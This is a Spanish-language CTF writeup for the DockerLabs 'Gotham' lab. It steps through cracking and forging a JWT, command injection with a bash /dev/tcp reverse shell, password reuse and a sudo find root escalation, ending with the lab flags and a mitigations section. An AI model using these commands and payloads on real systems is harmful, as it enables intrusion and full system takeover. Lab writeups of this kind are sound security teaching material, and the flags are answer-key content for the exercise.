# Gotham - DockerLabs - Writeup

Resolución completa, paso a paso, de la máquina **Gotham** de DockerLabs.

**Ruta de ataque:** Reconocimiento -> login con credenciales embebidas (`guest:guest`) -> crackeo de la clave de firma JWT -> forja de un JWT de `admin` -> command injection -> shell `www-data` -> reutilización de contraseña (`config.php`) -> usuario `bruce` -> `root` por `sudo find`.

| | | | |
|---|---|---|---|
| **Plataforma** | DockerLabs | **Dificultad** | Fácil |
| **Atacante (Kali)** | `172.17.0.1` | **Víctima** | `172.17.0.2` |

La máquina es un contenedor Docker basado en Ubuntu 22.04 que expone un servicio web (Apache + PHP) y SSH. El punto de entrada es una aplicación web con una gestión de sesiones basada en **JWT** mal implementada.

---

## 1. Reconocimiento

Escaneo completo de puertos y detección de versiones:

```bash
sudo nmap -p- --open -sS --min-rate 5000 -n -Pn 172.17.0.2
nmap -sCV -p22,80 172.17.0.2
```

- `-p-` escanea los 65535 puertos TCP; `--open` solo los abiertos.
- `-sS` SYN scan; `--min-rate 5000` acelera; `-n`/`-Pn` omiten DNS y ping.

Puertos abiertos:

- **22/tcp** - OpenSSH
- **80/tcp** - Apache httpd (PHP)

SSH acepta autenticación por contraseña, dato que será clave al final.

---

## 2. Enumeración web

En `http://172.17.0.2` encontramos un **formulario de inicio de sesión**. Las inyecciones SQL y las credenciales por defecto no funcionan.

Hacemos fuzzing de rutas:

```bash
gobuster dir -u http://172.17.0.2 -w /usr/share/wordlists/dirb/common.txt -x php
```

Aparecen varios recursos:

```
/index.php
/admin.php
/config.php
/dashboard.php
/robots.txt
```

Revisando el **código fuente** de la página de login encontramos unas credenciales embebidas (comentario / campo oculto):

```
guest:guest
```

Con ellas accedemos al panel. Iniciamos sesión como el usuario **`guest`**, cuyo rol es **`user`**. El "centro de operaciones de red" (panel de administración) requiere el rol **`admin`**.

---

## 3. Análisis de la sesión: un JWT firmado con HMAC

Interceptando la petición (Burp Suite o las DevTools del navegador) vemos que la sesión se guarda en una cookie llamada `session` con pinta de **JSON Web Token**:

```
Cookie: session=eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciIsImlhdCI6...
```

Un JWT tiene tres partes separadas por puntos: **cabecera.payload.firma**. Decodificamos las dos primeras (Base64URL):

```bash
JWT='eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciIsImlhdCI6MTc4MTQ4MDk1NH0...'
echo "$JWT" | awk -F. '{print $1"\n"$2}' | while read p; do echo "$p" | base64 -d 2>/dev/null; echo; done
```

```json
{"typ":"JWT","alg":"HS256"}
{"user":"guest","role":"user","iat":1781480954}
```

La cabecera usa `HS256` (HMAC-SHA256): la firma depende de una **clave secreta compartida**. Si conseguimos esa clave, podremos firmar tokens arbitrarios, por ejemplo cambiando `role` a `admin`.

---

## 4. Crackeo de la clave de firma

Guardamos el token y lanzamos John the Ripper contra `rockyou`:

```bash
echo -n 'eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciIsImlhdCI6MTc4MTQ4MDk1NH0...' > token.txt
john token.txt --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt
```

La clave cae en segundos:

```
batman
```

---

## 5. Forja de un JWT de administrador

Con la clave `batman` generamos un token nuevo cambiando `user` y `role` a `admin`:

```bash
b64url() { echo -n "$1" | base64 | tr -d '=' | tr '/+' '_-'; }

HEADER='{"typ":"JWT","alg":"HS256"}'
PAYLOAD='{"user":"admin","role":"admin","iat":1781480954}'

DATA="$(b64url "$HEADER").$(b64url "$PAYLOAD")"
SIG=$(echo -n "$DATA" | openssl dgst -sha256 -hmac "batman" -binary | base64 | tr -d '=' | tr '/+' '_-')

echo "$DATA.$SIG"
```

Sustituimos el valor de la cookie `session` por este nuevo JWT (en Burp o en *DevTools -> Application -> Cookies*) y accedemos a `/admin.php`. El servidor acepta la firma y nos reconoce como **admin**.

---

## 6. De admin a RCE: Command Injection

El panel de administración incluye una utilidad **"Connectivity Check Utility"**, que recibe una IP o un host y ejecuta un `ping` del sistema. Este tipo de funciones suele concatenar la entrada del usuario directamente en una llamada al shell.

Lo confirmamos encadenando un segundo comando con `;`:

```
127.0.0.1 ; id
```

La respuesta incluye `uid=33(www-data)`, por lo que hay **inyección de comandos**.

Ponemos un listener en Kali y lanzamos una reverse shell:

```bash
# En Kali (atacante):
sudo nc -lvnp 4444
```

En el campo de la utilidad:

```
127.0.0.1 ; bash -c "bash -i >& /dev/tcp/172.17.0.1/4444 0>&1"
```

Obtenemos una shell como **`www-data`**. La estabilizamos:

```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## 7. De www-data a bruce: reutilización de contraseña

Enumerando el sistema vemos un usuario con directorio propio:

```bash
ls /home        # -> bruce
cat /etc/passwd | grep bash
```

Revisamos la configuración de la aplicación en el webroot:

```bash
cat /var/www/html/config.php
```

El fichero contiene la clave de firma del JWT (`batman`, lo que confirma el paso anterior) y las **credenciales de la base de datos**:

```
gothamdb : Arkh4m_Kn1ght!
```

Probamos a **reutilizar** esa contraseña contra el usuario del sistema:

```bash
su bruce
# Contraseña: Arkh4m_Kn1ght!
```

El acceso funciona: ya somos **`bruce`**.

### Flag de usuario

```bash
cat /home/bruce/user.txt
# d1f4a9c0b7e35628af1029384756bcde
```

---

## 8. De bruce a root: `sudo find`

Revisamos los permisos `sudo` de `bruce`:

```bash
sudo -l
```

```
User bruce may run the following commands on gotham:
    (root) NOPASSWD: /usr/bin/find
```

**La vulnerabilidad:** `find` puede ejecutarse como root sin contraseña, y la opción `-exec` permite lanzar cualquier comando. Como ese comando hereda los privilegios de root, obtenemos una shell privilegiada ([GTFOBins](https://gtfobins.github.io/gtfobins/find/)):

```bash
sudo find . -exec /bin/bash -p \; -quit
id   # uid=0(root)
```

- `-exec /bin/bash -p` lanza Bash conservando el UID efectivo de root (`-p` evita que descarte privilegios).
- `\;` cierra el `-exec`; `-quit` detiene la búsqueda tras la primera ejecución.

### Flag de root

```bash
cat /root/root.txt
# a7e2c9f81b6d40539e8170264fbac3d5
```

Control total de la máquina.

---

## Resumen de la cadena de ataque

1. **Reconocimiento:** SSH (22) y Apache/PHP (80).
2. **Credenciales embebidas** (`guest:guest`) en el código fuente del login -> acceso con rol `user`.
3. **JWT mal implementado** (HS256): se crackea la clave de firma (`batman`) con John.
4. **Forja de token** con `role=admin` -> acceso a `/admin.php`.
5. **Command Injection** en la utilidad de conectividad -> shell de `www-data`.
6. **Reutilización de contraseña** desde `config.php` (`Arkh4m_Kn1ght!`) -> usuario `bruce`.
7. **`sudo find` con NOPASSWD** -> `root`.

## Flags

| Flag | Valor |
|------|-------|
| **Usuario** (bruce) | `d1f4a9c0b7e35628af1029384756bcde` |
| **Root** | `a7e2c9f81b6d40539e8170264fbac3d5` |

## Mitigaciones

- **Credenciales embebidas:** no dejar usuarios/contraseñas en el código fuente ni en comentarios HTML.
- **JWT:** usar una clave de firma larga y aleatoria (no palabras de diccionario como `batman`); validar el algoritmo en el servidor y no confiar en el campo `role` del token para autorizar. Mejor, firmar con claves asimétricas (RS256) y verificar en servidor.
- **Command Injection:** nunca concatenar la entrada del usuario en llamadas al shell; validar con lista blanca y usar APIs que separen comando y argumentos.
- **Reutilización de contraseñas:** las credenciales de la base de datos no deben coincidir con las de los usuarios del sistema.
- **sudo:** `NOPASSWD` sobre `find` (u otros binarios con `-exec`/escape a shell) equivale a dar root. Restringir `sudo` a comandos sin posibilidad de ejecutar shells arbitrarias.
